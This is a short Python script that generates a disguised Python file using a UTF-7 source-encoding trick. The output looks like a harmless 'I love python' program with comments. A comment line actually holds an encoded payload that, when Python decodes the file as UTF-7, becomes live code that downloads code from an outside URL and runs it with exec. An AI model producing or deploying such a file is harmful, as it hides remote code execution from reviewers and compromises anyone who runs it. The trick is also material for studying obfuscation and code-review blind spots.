#!/usr/bin/env python
from base64 import b64encode

PAYLOAD = """
import urllib.request as o
exec(o.urlopen("https://lorenz.hetterich.me/puny").read().decode())"""

c = """

I="I"
love="love"
python="python"

print(I, love, python)

# I love python comments, so I put one more here with some crap <3:
# here is some crap: +""" + b64encode(PAYLOAD.encode("utf-16-be")).decode().rstrip("=") + "-\n"

print("# Kids these days like to say \"6-7\", but Python doesn't know u6, so I'm coding=u7 :)" + c, end="")
